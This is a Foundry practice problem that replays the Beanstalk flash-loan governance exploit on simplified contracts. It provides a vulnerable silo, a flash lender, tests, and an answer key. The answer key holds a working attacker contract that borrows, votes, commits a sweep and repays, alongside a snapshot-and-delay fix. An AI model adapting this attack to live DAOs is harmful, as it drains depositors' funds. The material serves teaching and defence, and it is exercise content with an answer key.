# Problem 1332: Beanstalk Replay: A Flash Loan Buys the Governance Vote

- **Difficulty:** Hard
- **Topics:** incident replay, governance attacks, flash loans, voting power snapshots, voting delay, `Checkpoints`, exploit and fix tests in Foundry
- **Source:** Original · [Halborn: Explained, The Beanstalk Hack (April 2022)](https://halborn.com/explained-the-beanstalk-hack-april-2022/), [Beanstalk: Governance Exploit](https://bean.money/blog/beanstalk-governance-exploit), [Rekt: Beanstalk](https://rekt.news/beanstalk-rekt/), [OpenZeppelin: Governance](https://docs.openzeppelin.com/contracts/5.x/governance)

## Real-world context

**From security reviews:** a guide to becoming a smart contract auditor that recommends practising on public audit contests and says "Your performance on these public leaderboards becomes your resume in this highly meritocratic field." ([Trail of Bits: Becoming a smart contract auditor](https://blog.trailofbits.com/2025/07/23/inside-ethcc8-becoming-a-smart-contract-auditor/)).

Governance attacks are a standard contest and audit finding: any vote that is counted from live balances
can be bought for one transaction with a flash loan. A fix you can defend names the snapshot and the delay,
and a test proves that the same attack now fails.

## Problem

On 17 April 2022 an attacker took about 181 million USD from the Beanstalk protocol and kept about 76
million. Beanstalk had an `emergencyCommit` path: a proposal could be committed one day after it was
created if at least two thirds of the voting power had voted for it, and voting power came from assets
deposited into the protocol and was read at the moment of the vote. The attacker created two malicious
proposals, waited out the one-day delay, borrowed roughly a billion USD in flash loans, deposited enough to
hold a supermajority, voted, committed, drained the protocol and repaid the loans from the proceeds.
Amounts and code below are simplified; the root cause is the real one: voting power was not measured in a
way a flash loan cannot fake.

`SiloVulnerable1332` (given) takes deposits of BEAN and holds them. One BEAN gives one stalk (voting
power) at once:

- `deposit(amount)` pulls BEAN and raises `stalk[msg.sender]` and `totalStalk`. `withdraw(amount)` reverts
  `InsufficientStalk()` above the caller's stalk, otherwise lowers both and sends the BEAN.
- `propose(target, data)` reverts `NoStalk()` for a caller without stalk and returns the new proposal id
  (0, 1, 2, ...).
- `vote(id)` reverts `UnknownProposal(id)`, `AlreadyVoted(id)`, or `NoStalk()` when the weight is zero.
  It adds the voter's **current** stalk to the proposal's `yes`.
- `emergencyCommit(id)` reverts `AlreadyCommitted(id)`, then `TooEarly(id)` unless a day has passed since the
  proposal was created, then `QuorumNotReached(id)` unless `yes * 3 >= totalStalk * 2` (current total). It
  then marks the proposal committed and runs `target.call(data)`, reverting `CommitFailed(id)` if that
  call fails.
- `sweep(to)` can only be called by the silo itself, that is by a committed proposal, and sends `to` the
  silo's entire BEAN balance. It stands for the arbitrary code that a real proposal could run.

The silo holds the deposits of Alice (40,000 BEAN) and Bob (30,000 BEAN). `FlashLender1332` (given) holds
2,000,000 BEAN and lends it for a fee of 9 basis points, reverting `NotRepaid()` if the loan plus fee is not
back; it calls `onFlashLoan(amount, fee)` on the borrower.

Do two things:

1. **Exploit.** Complete `BeanstalkAttacker1332`.
   - `stakeAndPropose(seed)` (day 0): approve the silo for BEAN, deposit `seed`, call `propose(silo,
     abi.encodeCall(ISilo1332.sweep, (address(this))))` and store the id in `proposalId`.
   - `strike(loan, to)` (a day later): take a flash loan of `loan` BEAN from the lender, then send `to`
     all the BEAN the attacker holds.
   - `onFlashLoan(amount, fee)`: deposit the whole loan, vote on `proposalId`, call `emergencyCommit`, and
     repay `amount + fee` to the lender.
2. **Fix.** `Silo1332` starts as a copy of the vulnerable silo plus checkpoints (given): every deposit and
   withdrawal records the account's stalk and the total stalk, and `stalkAt(account, timepoint)` and
   `totalStalkAt(timepoint)` return the latest recorded value at or before `timepoint`. Add the snapshot
   and the delay:
   - `propose` stores `snapshot = block.timestamp + VOTING_DELAY` (one day) in the proposal.
   - `vote(id)` reverts `VotingNotOpen(id)` unless `block.timestamp > snapshot`, and its weight is
     `stalkAt(msg.sender, snapshot)` (zero still reverts `NoStalk()`).
   - `emergencyCommit` compares `yes * 3` with `totalStalkAt(snapshot) * 2`.

## Examples

```text
start: silo holds 70_000 BEAN (Alice 40_000, Bob 30_000), lender 2_000_000, attacker holds 100 BEAN

vulnerable silo
  day 0   stakeAndPropose(100): stalk 100, proposal 0 = sweep(attacker)
  day 1   strike(1_000_000, mallory) in one transaction:
            borrow 1_000_000; deposit; vote: yes = 1_000_100; total = 1_070_100;
            1_000_100 * 3 >= 1_070_100 * 2, so emergencyCommit passes and sweep sends the silo's
            1_070_100 BEAN to the attacker; repay 1_000_900 (1_000_000 + fee 900)
  result  mallory holds 69_200 BEAN, the silo holds 0, the lender holds 2_000_900; Alice and Bob are
          still credited 40_000 and 30_000 stalk with no BEAN behind them
  strike right after proposing (day 0): revert TooEarly(0)

fixed silo (VOTING_DELAY 1 day, snapshot = day 1)
  strike on day 1 exactly:        vote reverts VotingNotOpen(0)
  strike one second after day 1:  the attacker's stalk at the snapshot is 100, so yes = 100 and
                                  emergencyCommit reverts QuorumNotReached(0); everything is rolled back
  Alice (40_000) and Bob (30_000) vote after the snapshot: commit succeeds
  Carol deposits 500_000 after the snapshot: her vote reverts NoStalk(), the quorum still counts
  70_000 as the total
```

## Constraints

- BEAN amounts in the tests stay below 2^100. Only `BeanstalkAttacker1332` and the three marked places of
  `Silo1332` are yours.
- The one-day `TooEarly` rule stays in both silos as given.

## Hints

1. The vulnerable `vote` and `emergencyCommit` both read balances at the time of the call: that is the
   whole exploit, so the attacker only needs the borrowed BEAN inside one transaction.
2. If voting were allowed in the same block as the snapshot, a flash loan would still count. A snapshot that
   lies in the future, plus a rule that voting opens only strictly after it, forces the stake to be held
   across that timestamp.
3. The silo repays the flash loan out of its own sweep, which is why the attacker needs no capital of its
   own beyond the seed.

## Starter code

Write your code in [`solidity/src/practice/p1332_beanstalk_flash_governance_replay.sol`](../solidity/src/practice/p1332_beanstalk_flash_governance_replay.sol) (replace every `revert("Write your solution here");`, keep the tests unchanged), then run:

```bash
cd solidity
forge test --match-path src/practice/p1332_beanstalk_flash_governance_replay.sol -vv
```

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

import {Test} from "forge-std/Test.sol";
import {ERC20} from "@openzeppelin/contracts/token/ERC20/ERC20.sol";
import {Checkpoints} from "@openzeppelin/contracts/utils/structs/Checkpoints.sol";

contract BeanToken1332 is ERC20 {
    constructor() ERC20("Bean", "BEAN") {}

    function mint(address to, uint256 amount) external {
        _mint(to, amount);
    }
}

interface ISilo1332 {
    function deposit(uint256 amount) external;
    function withdraw(uint256 amount) external;
    function propose(address target, bytes calldata data) external returns (uint256 id);
    function vote(uint256 id) external;
    function emergencyCommit(uint256 id) external;
    function sweep(address to) external;
    function stalk(address account) external view returns (uint256);
    function totalStalk() external view returns (uint256);
}

interface IFlashBorrower1332 {
    function onFlashLoan(uint256 amount, uint256 fee) external;
}

/// Given: a flash lender with a fee of 9 basis points.
contract FlashLender1332 {
    error NotRepaid();

    uint256 public constant FEE_BPS = 9;

    BeanToken1332 public immutable bean;

    constructor(BeanToken1332 bean_) {
        bean = bean_;
    }

    function flashLoan(uint256 amount) external {
        uint256 balanceBefore = bean.balanceOf(address(this));
        uint256 fee = amount * FEE_BPS / 10_000;
        bean.transfer(msg.sender, amount);
        IFlashBorrower1332(msg.sender).onFlashLoan(amount, fee);
        if (bean.balanceOf(address(this)) < balanceBefore + fee) revert NotRepaid();
    }
}

/// Given: the silo as it was exploited. Votes and the quorum are read from live balances.
contract SiloVulnerable1332 is ISilo1332 {
    error InsufficientStalk();
    error NoStalk();
    error UnknownProposal(uint256 id);
    error AlreadyVoted(uint256 id);
    error AlreadyCommitted(uint256 id);
    error TooEarly(uint256 id);
    error QuorumNotReached(uint256 id);
    error CommitFailed(uint256 id);
    error OnlyGovernance();

    struct Proposal {
        address target;
        bytes data;
        uint256 createdAt;
        uint256 yes;
        bool committed;
    }

    uint256 public constant EMERGENCY_DELAY = 1 days;

    BeanToken1332 public immutable bean;
    mapping(address account => uint256) public stalk;
    uint256 public totalStalk;
    uint256 public proposalCount;
    mapping(uint256 id => Proposal) internal proposals;
    mapping(uint256 id => mapping(address voter => bool)) public hasVoted;

    constructor(BeanToken1332 bean_) {
        bean = bean_;
    }

    function deposit(uint256 amount) external {
        bean.transferFrom(msg.sender, address(this), amount);
        stalk[msg.sender] += amount;
        totalStalk += amount;
    }

    function withdraw(uint256 amount) external {
        if (stalk[msg.sender] < amount) revert InsufficientStalk();
        stalk[msg.sender] -= amount;
        totalStalk -= amount;
        bean.transfer(msg.sender, amount);
    }

    function propose(address target, bytes calldata data) external returns (uint256 id) {
        if (stalk[msg.sender] == 0) revert NoStalk();
        id = proposalCount++;
        Proposal storage p = proposals[id];
        p.target = target;
        p.data = data;
        p.createdAt = block.timestamp;
    }

    function vote(uint256 id) external {
        if (id >= proposalCount) revert UnknownProposal(id);
        Proposal storage p = proposals[id];
        if (hasVoted[id][msg.sender]) revert AlreadyVoted(id);
        uint256 weight = stalk[msg.sender];
        if (weight == 0) revert NoStalk();
        hasVoted[id][msg.sender] = true;
        p.yes += weight;
    }

    function emergencyCommit(uint256 id) external {
        if (id >= proposalCount) revert UnknownProposal(id);
        Proposal storage p = proposals[id];
        if (p.committed) revert AlreadyCommitted(id);
        if (block.timestamp < p.createdAt + EMERGENCY_DELAY) revert TooEarly(id);
        uint256 total = totalStalk;
        if (p.yes * 3 < total * 2) revert QuorumNotReached(id);
        p.committed = true;
        (bool ok,) = p.target.call(p.data);
        if (!ok) revert CommitFailed(id);
    }

    function sweep(address to) external {
        if (msg.sender != address(this)) revert OnlyGovernance();
        bean.transfer(to, bean.balanceOf(address(this)));
    }
}

/// The fix: votes and the quorum are read from a snapshot taken a voting delay after the proposal.
contract Silo1332 is ISilo1332 {
    using Checkpoints for Checkpoints.Trace208;

    error InsufficientStalk();
    error NoStalk();
    error UnknownProposal(uint256 id);
    error AlreadyVoted(uint256 id);
    error AlreadyCommitted(uint256 id);
    error TooEarly(uint256 id);
    error VotingNotOpen(uint256 id);
    error QuorumNotReached(uint256 id);
    error CommitFailed(uint256 id);
    error OnlyGovernance();

    struct Proposal {
        address target;
        bytes data;
        uint256 createdAt;
        uint256 snapshot;
        uint256 yes;
        bool committed;
    }

    uint256 public constant EMERGENCY_DELAY = 1 days;
    uint256 public constant VOTING_DELAY = 1 days;

    BeanToken1332 public immutable bean;
    mapping(address account => uint256) public stalk;
    uint256 public totalStalk;
    uint256 public proposalCount;
    mapping(uint256 id => Proposal) internal proposals;
    mapping(uint256 id => mapping(address voter => bool)) public hasVoted;
    mapping(address account => Checkpoints.Trace208) private _stalkHistory;
    Checkpoints.Trace208 private _totalHistory;

    constructor(BeanToken1332 bean_) {
        bean = bean_;
    }

    /// Stalk of `account` at the end of `timepoint` (the latest checkpoint at or before it).
    function stalkAt(address account, uint256 timepoint) public view returns (uint256) {
        return _stalkHistory[account].upperLookupRecent(uint48(timepoint));
    }

    /// Total stalk at the end of `timepoint`.
    function totalStalkAt(uint256 timepoint) public view returns (uint256) {
        return _totalHistory.upperLookupRecent(uint48(timepoint));
    }

    function _record(address account) internal {
        _stalkHistory[account].push(uint48(block.timestamp), uint208(stalk[account]));
        _totalHistory.push(uint48(block.timestamp), uint208(totalStalk));
    }

    function deposit(uint256 amount) external {
        bean.transferFrom(msg.sender, address(this), amount);
        stalk[msg.sender] += amount;
        totalStalk += amount;
        _record(msg.sender);
    }

    function withdraw(uint256 amount) external {
        if (stalk[msg.sender] < amount) revert InsufficientStalk();
        stalk[msg.sender] -= amount;
        totalStalk -= amount;
        _record(msg.sender);
        bean.transfer(msg.sender, amount);
    }

    function propose(address target, bytes calldata data) external returns (uint256 id) {
        if (stalk[msg.sender] == 0) revert NoStalk();
        id = proposalCount++;
        Proposal storage p = proposals[id];
        p.target = target;
        p.data = data;
        p.createdAt = block.timestamp;
        p.snapshot = block.timestamp;
    }

    function vote(uint256 id) external {
        if (id >= proposalCount) revert UnknownProposal(id);
        Proposal storage p = proposals[id];
        if (hasVoted[id][msg.sender]) revert AlreadyVoted(id);
        uint256 weight = stalk[msg.sender];
        if (weight == 0) revert NoStalk();
        hasVoted[id][msg.sender] = true;
        p.yes += weight;
    }

    function emergencyCommit(uint256 id) external {
        if (id >= proposalCount) revert UnknownProposal(id);
        Proposal storage p = proposals[id];
        if (p.committed) revert AlreadyCommitted(id);
        if (block.timestamp < p.createdAt + EMERGENCY_DELAY) revert TooEarly(id);
        uint256 total = totalStalk;
        if (p.yes * 3 < total * 2) revert QuorumNotReached(id);
        p.committed = true;
        (bool ok,) = p.target.call(p.data);
        if (!ok) revert CommitFailed(id);
    }

    function sweep(address to) external {
        if (msg.sender != address(this)) revert OnlyGovernance();
        bean.transfer(to, bean.balanceOf(address(this)));
    }
}

/// The exploit: a day-0 proposal with a tiny stake, and a day-1 strike paid for by a flash loan.
contract BeanstalkAttacker1332 is IFlashBorrower1332 {
    BeanToken1332 public immutable bean;
    FlashLender1332 public immutable lender;
    ISilo1332 public immutable silo;
    uint256 public proposalId;

    constructor(BeanToken1332 bean_, FlashLender1332 lender_, ISilo1332 silo_) {
        bean = bean_;
        lender = lender_;
        silo = silo_;
    }

    function stakeAndPropose(uint256 seed) external {
        revert("Write your solution here");
    }

    function strike(uint256 loan, address to) external {
        revert("Write your solution here");
    }

    function onFlashLoan(uint256 amount, uint256 fee) external {
        revert("Write your solution here");
    }
}

/// A harmless proposal target for the honest DAO.
contract SettingTarget1332 {
    uint256 public value;

    function setValue(uint256 newValue) external {
        value = newValue;
    }
}
```

## Tests

<details>
<summary>Show the tests used to check your solution</summary>

```solidity
contract BeanstalkReplayTest1332 is Test {
    BeanToken1332 internal bean;
    FlashLender1332 internal lender;
    SiloVulnerable1332 internal vulnerable;
    Silo1332 internal fixedSilo;
    SettingTarget1332 internal setting;
    address internal alice = makeAddr("alice");
    address internal bob = makeAddr("bob");
    address internal carol = makeAddr("carol");
    address internal mallory = makeAddr("mallory");

    function setUp() public {
        bean = new BeanToken1332();
        lender = new FlashLender1332(bean);
        vulnerable = new SiloVulnerable1332(bean);
        fixedSilo = new Silo1332(bean);
        setting = new SettingTarget1332();
        bean.mint(address(lender), 2_000_000 ether);
        _deposit(vulnerable, alice, 40_000 ether);
        _deposit(vulnerable, bob, 30_000 ether);
        _deposit(fixedSilo, alice, 40_000 ether);
        _deposit(fixedSilo, bob, 30_000 ether);
    }

    function _deposit(ISilo1332 silo, address user, uint256 amount) internal {
        bean.mint(user, amount);
        vm.startPrank(user);
        bean.approve(address(silo), amount);
        silo.deposit(amount);
        vm.stopPrank();
    }

    function _attacker(ISilo1332 silo) internal returns (BeanstalkAttacker1332 attacker) {
        attacker = new BeanstalkAttacker1332(bean, lender, silo);
        bean.mint(address(attacker), 100 ether);
        attacker.stakeAndPropose(100 ether);
        assertEq(attacker.proposalId(), 0);
    }

    function test_flash_loaned_stalk_commits_a_sweep_on_the_vulnerable_silo() public {
        BeanstalkAttacker1332 attacker = _attacker(vulnerable);
        skip(1 days);
        attacker.strike(1_000_000 ether, mallory);

        assertEq(bean.balanceOf(mallory), 69_200 ether); // 1_070_100 swept, 1_000_900 repaid
        assertEq(bean.balanceOf(address(vulnerable)), 0);
        assertEq(bean.balanceOf(address(lender)), 2_000_900 ether);
        assertEq(bean.balanceOf(address(attacker)), 0);
        // the depositors are still credited, with nothing behind the credit
        assertEq(vulnerable.stalk(alice), 40_000 ether);
        assertEq(vulnerable.stalk(bob), 30_000 ether);
    }

    function test_the_one_day_delay_counted_from_the_proposal_and_did_not_help() public {
        BeanstalkAttacker1332 attacker = _attacker(vulnerable);
        vm.expectRevert(abi.encodeWithSelector(SiloVulnerable1332.TooEarly.selector, 0));
        attacker.strike(1_000_000 ether, mallory);

        skip(1 days); // the day passes while the attacker holds only 100 stalk, then the loan arrives
        attacker.strike(1_000_000 ether, mallory);
        assertEq(bean.balanceOf(address(vulnerable)), 0);
    }

    function test_votes_are_not_open_on_the_snapshot_second() public {
        BeanstalkAttacker1332 attacker = _attacker(fixedSilo);
        skip(1 days);
        vm.expectRevert(abi.encodeWithSelector(Silo1332.VotingNotOpen.selector, 0));
        attacker.strike(1_000_000 ether, mallory);
        assertEq(bean.balanceOf(address(fixedSilo)), 70_100 ether);
        assertEq(bean.balanceOf(address(lender)), 2_000_000 ether);
    }

    function test_the_snapshot_ignores_stalk_bought_after_the_proposal() public {
        BeanstalkAttacker1332 attacker = _attacker(fixedSilo);
        skip(1 days + 1);
        vm.expectRevert(abi.encodeWithSelector(Silo1332.QuorumNotReached.selector, 0));
        attacker.strike(1_000_000 ether, mallory);

        // the whole transaction was rolled back: nothing moved
        assertEq(bean.balanceOf(address(fixedSilo)), 70_100 ether);
        assertEq(bean.balanceOf(address(lender)), 2_000_000 ether);
        assertEq(bean.balanceOf(mallory), 0);
        assertEq(fixedSilo.stalk(address(attacker)), 100 ether);
    }

    function testFuzz_no_flash_loan_size_passes_the_fixed_quorum(uint96 size) public {
        uint256 loan = bound(size, 1 ether, 2_000_000 ether);
        BeanstalkAttacker1332 attacker = _attacker(fixedSilo);
        skip(1 days + 1);
        vm.expectRevert(abi.encodeWithSelector(Silo1332.QuorumNotReached.selector, 0));
        attacker.strike(loan, mallory);
    }

    function test_an_honest_dao_still_passes_a_proposal_after_the_delay() public {
        vm.prank(alice);
        uint256 id = fixedSilo.propose(address(setting), abi.encodeCall(SettingTarget1332.setValue, (7)));
        assertEq(id, 0);

        // voting is not open yet, not even for the proposer
        vm.prank(alice);
        vm.expectRevert(abi.encodeWithSelector(Silo1332.VotingNotOpen.selector, id));
        fixedSilo.vote(id);

        skip(1 days + 1);
        vm.prank(alice);
        fixedSilo.vote(id);
        vm.prank(bob);
        fixedSilo.vote(id);
        fixedSilo.emergencyCommit(id);
        assertEq(setting.value(), 7);

        vm.expectRevert(abi.encodeWithSelector(Silo1332.AlreadyCommitted.selector, id));
        fixedSilo.emergencyCommit(id);

        vm.prank(alice);
        fixedSilo.withdraw(40_000 ether);
        assertEq(bean.balanceOf(alice), 40_000 ether);
    }

    function test_stalk_bought_after_the_snapshot_cannot_vote_or_dilute_the_quorum() public {
        vm.prank(alice);
        uint256 id = fixedSilo.propose(address(setting), abi.encodeCall(SettingTarget1332.setValue, (9)));
        skip(1 days + 1);
        _deposit(fixedSilo, carol, 500_000 ether);

        vm.prank(carol);
        vm.expectRevert(abi.encodeWithSelector(Silo1332.NoStalk.selector));
        fixedSilo.vote(id);

        vm.prank(alice);
        fixedSilo.vote(id);
        vm.prank(bob);
        fixedSilo.vote(id);
        assertEq(fixedSilo.totalStalk(), 570_000 ether); // live total, but the quorum uses the snapshot
        assertEq(fixedSilo.totalStalkAt(block.timestamp - 1), 70_000 ether);
        fixedSilo.emergencyCommit(id);
        assertEq(setting.value(), 9);
    }
}
```

</details>

## Answer

<details>
<summary>Show the answer</summary>

**Idea:** the exploit needs two things to be read from the present: the voter's weight and the total
against which the supermajority is measured. A flash loan raises both inside one transaction, and the
proposal's own sweep hands the loan back. Fixing it means measuring both at a moment the voter cannot
influence in the same transaction. `snapshot = creation + VOTING_DELAY` gives that moment, `block.timestamp >
snapshot` ensures the checkpoint at the snapshot is final, and stake that arrives later is worth nothing
for this proposal. This is how OpenZeppelin's Governor works (`votingDelay`, `getPastVotes`).

**Solidity concepts:**

- Checkpoint histories keyed by timestamp let a contract answer "what was the balance at time t?" with a
  binary search; a second write in the same timestamp replaces the value, so only the end-of-timestamp
  state is recorded
  ([`Checkpoints`](https://docs.openzeppelin.com/contracts/5.x/api/utils#Checkpoints)).
- `abi.encodeCall(Contract.fn, (args))` builds type-checked calldata
  ([ABI encoding functions](https://docs.soliditylang.org/en/latest/units-and-global-variables.html#abi-encoding-and-decoding-functions)).
- A low-level `call` returns a success flag instead of reverting, so the caller decides how to react
  ([members of addresses](https://docs.soliditylang.org/en/latest/types.html#members-of-addresses)).
- Foundry's `skip(seconds)` advances `block.timestamp`
  ([warp](https://getfoundry.sh/reference/cheatcodes/warp)).

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

import {Test} from "forge-std/Test.sol";
import {ERC20} from "@openzeppelin/contracts/token/ERC20/ERC20.sol";
import {Checkpoints} from "@openzeppelin/contracts/utils/structs/Checkpoints.sol";

contract BeanToken1332 is ERC20 {
    constructor() ERC20("Bean", "BEAN") {}

    function mint(address to, uint256 amount) external {
        _mint(to, amount);
    }
}

interface ISilo1332 {
    function deposit(uint256 amount) external;
    function withdraw(uint256 amount) external;
    function propose(address target, bytes calldata data) external returns (uint256 id);
    function vote(uint256 id) external;
    function emergencyCommit(uint256 id) external;
    function sweep(address to) external;
    function stalk(address account) external view returns (uint256);
    function totalStalk() external view returns (uint256);
}

interface IFlashBorrower1332 {
    function onFlashLoan(uint256 amount, uint256 fee) external;
}

/// Given: a flash lender with a fee of 9 basis points.
contract FlashLender1332 {
    error NotRepaid();

    uint256 public constant FEE_BPS = 9;

    BeanToken1332 public immutable bean;

    constructor(BeanToken1332 bean_) {
        bean = bean_;
    }

    function flashLoan(uint256 amount) external {
        uint256 balanceBefore = bean.balanceOf(address(this));
        uint256 fee = amount * FEE_BPS / 10_000;
        bean.transfer(msg.sender, amount);
        IFlashBorrower1332(msg.sender).onFlashLoan(amount, fee);
        if (bean.balanceOf(address(this)) < balanceBefore + fee) revert NotRepaid();
    }
}

/// Given: the silo as it was exploited. Votes and the quorum are read from live balances.
contract SiloVulnerable1332 is ISilo1332 {
    error InsufficientStalk();
    error NoStalk();
    error UnknownProposal(uint256 id);
    error AlreadyVoted(uint256 id);
    error AlreadyCommitted(uint256 id);
    error TooEarly(uint256 id);
    error QuorumNotReached(uint256 id);
    error CommitFailed(uint256 id);
    error OnlyGovernance();

    struct Proposal {
        address target;
        bytes data;
        uint256 createdAt;
        uint256 yes;
        bool committed;
    }

    uint256 public constant EMERGENCY_DELAY = 1 days;

    BeanToken1332 public immutable bean;
    mapping(address account => uint256) public stalk;
    uint256 public totalStalk;
    uint256 public proposalCount;
    mapping(uint256 id => Proposal) internal proposals;
    mapping(uint256 id => mapping(address voter => bool)) public hasVoted;

    constructor(BeanToken1332 bean_) {
        bean = bean_;
    }

    function deposit(uint256 amount) external {
        bean.transferFrom(msg.sender, address(this), amount);
        stalk[msg.sender] += amount;
        totalStalk += amount;
    }

    function withdraw(uint256 amount) external {
        if (stalk[msg.sender] < amount) revert InsufficientStalk();
        stalk[msg.sender] -= amount;
        totalStalk -= amount;
        bean.transfer(msg.sender, amount);
    }

    function propose(address target, bytes calldata data) external returns (uint256 id) {
        if (stalk[msg.sender] == 0) revert NoStalk();
        id = proposalCount++;
        Proposal storage p = proposals[id];
        p.target = target;
        p.data = data;
        p.createdAt = block.timestamp;
    }

    function vote(uint256 id) external {
        if (id >= proposalCount) revert UnknownProposal(id);
        Proposal storage p = proposals[id];
        if (hasVoted[id][msg.sender]) revert AlreadyVoted(id);
        uint256 weight = stalk[msg.sender];
        if (weight == 0) revert NoStalk();
        hasVoted[id][msg.sender] = true;
        p.yes += weight;
    }

    function emergencyCommit(uint256 id) external {
        if (id >= proposalCount) revert UnknownProposal(id);
        Proposal storage p = proposals[id];
        if (p.committed) revert AlreadyCommitted(id);
        if (block.timestamp < p.createdAt + EMERGENCY_DELAY) revert TooEarly(id);
        uint256 total = totalStalk;
        if (p.yes * 3 < total * 2) revert QuorumNotReached(id);
        p.committed = true;
        (bool ok,) = p.target.call(p.data);
        if (!ok) revert CommitFailed(id);
    }

    function sweep(address to) external {
        if (msg.sender != address(this)) revert OnlyGovernance();
        bean.transfer(to, bean.balanceOf(address(this)));
    }
}

/// The fix: votes and the quorum are read from a snapshot taken a voting delay after the proposal.
contract Silo1332 is ISilo1332 {
    using Checkpoints for Checkpoints.Trace208;

    error InsufficientStalk();
    error NoStalk();
    error UnknownProposal(uint256 id);
    error AlreadyVoted(uint256 id);
    error AlreadyCommitted(uint256 id);
    error TooEarly(uint256 id);
    error VotingNotOpen(uint256 id);
    error QuorumNotReached(uint256 id);
    error CommitFailed(uint256 id);
    error OnlyGovernance();

    struct Proposal {
        address target;
        bytes data;
        uint256 createdAt;
        uint256 snapshot;
        uint256 yes;
        bool committed;
    }

    uint256 public constant EMERGENCY_DELAY = 1 days;
    uint256 public constant VOTING_DELAY = 1 days;

    BeanToken1332 public immutable bean;
    mapping(address account => uint256) public stalk;
    uint256 public totalStalk;
    uint256 public proposalCount;
    mapping(uint256 id => Proposal) internal proposals;
    mapping(uint256 id => mapping(address voter => bool)) public hasVoted;
    mapping(address account => Checkpoints.Trace208) private _stalkHistory;
    Checkpoints.Trace208 private _totalHistory;

    constructor(BeanToken1332 bean_) {
        bean = bean_;
    }

    /// Stalk of `account` at the end of `timepoint` (the latest checkpoint at or before it).
    function stalkAt(address account, uint256 timepoint) public view returns (uint256) {
        return _stalkHistory[account].upperLookupRecent(uint48(timepoint));
    }

    /// Total stalk at the end of `timepoint`.
    function totalStalkAt(uint256 timepoint) public view returns (uint256) {
        return _totalHistory.upperLookupRecent(uint48(timepoint));
    }

    function _record(address account) internal {
        _stalkHistory[account].push(uint48(block.timestamp), uint208(stalk[account]));
        _totalHistory.push(uint48(block.timestamp), uint208(totalStalk));
    }

    function deposit(uint256 amount) external {
        bean.transferFrom(msg.sender, address(this), amount);
        stalk[msg.sender] += amount;
        totalStalk += amount;
        _record(msg.sender);
    }

    function withdraw(uint256 amount) external {
        if (stalk[msg.sender] < amount) revert InsufficientStalk();
        stalk[msg.sender] -= amount;
        totalStalk -= amount;
        _record(msg.sender);
        bean.transfer(msg.sender, amount);
    }

    function propose(address target, bytes calldata data) external returns (uint256 id) {
        if (stalk[msg.sender] == 0) revert NoStalk();
        id = proposalCount++;
        Proposal storage p = proposals[id];
        p.target = target;
        p.data = data;
        p.createdAt = block.timestamp;
        p.snapshot = block.timestamp + VOTING_DELAY;
    }

    function vote(uint256 id) external {
        if (id >= proposalCount) revert UnknownProposal(id);
        Proposal storage p = proposals[id];
        if (hasVoted[id][msg.sender]) revert AlreadyVoted(id);
        if (block.timestamp <= p.snapshot) revert VotingNotOpen(id);
        uint256 weight = stalkAt(msg.sender, p.snapshot);
        if (weight == 0) revert NoStalk();
        hasVoted[id][msg.sender] = true;
        p.yes += weight;
    }

    function emergencyCommit(uint256 id) external {
        if (id >= proposalCount) revert UnknownProposal(id);
        Proposal storage p = proposals[id];
        if (p.committed) revert AlreadyCommitted(id);
        if (block.timestamp < p.createdAt + EMERGENCY_DELAY) revert TooEarly(id);
        uint256 total = totalStalkAt(p.snapshot);
        if (p.yes * 3 < total * 2) revert QuorumNotReached(id);
        p.committed = true;
        (bool ok,) = p.target.call(p.data);
        if (!ok) revert CommitFailed(id);
    }

    function sweep(address to) external {
        if (msg.sender != address(this)) revert OnlyGovernance();
        bean.transfer(to, bean.balanceOf(address(this)));
    }
}

/// The exploit: a day-0 proposal with a tiny stake, and a day-1 strike paid for by a flash loan.
contract BeanstalkAttacker1332 is IFlashBorrower1332 {
    BeanToken1332 public immutable bean;
    FlashLender1332 public immutable lender;
    ISilo1332 public immutable silo;
    uint256 public proposalId;

    constructor(BeanToken1332 bean_, FlashLender1332 lender_, ISilo1332 silo_) {
        bean = bean_;
        lender = lender_;
        silo = silo_;
    }

    function stakeAndPropose(uint256 seed) external {
        bean.approve(address(silo), type(uint256).max);
        silo.deposit(seed);
        proposalId = silo.propose(address(silo), abi.encodeCall(ISilo1332.sweep, (address(this))));
    }

    function strike(uint256 loan, address to) external {
        lender.flashLoan(loan);
        bean.transfer(to, bean.balanceOf(address(this)));
    }

    function onFlashLoan(uint256 amount, uint256 fee) external {
        silo.deposit(amount);
        silo.vote(proposalId);
        silo.emergencyCommit(proposalId);
        bean.transfer(address(lender), amount + fee);
    }
}

/// A harmless proposal target for the honest DAO.
contract SettingTarget1332 {
    uint256 public value;

    function setValue(uint256 newValue) external {
        value = newValue;
    }
}
```

Full tested solution: [`solidity/src/solutions/p1332_beanstalk_flash_governance_replay.sol`](../solidity/src/solutions/p1332_beanstalk_flash_governance_replay.sol)

</details>
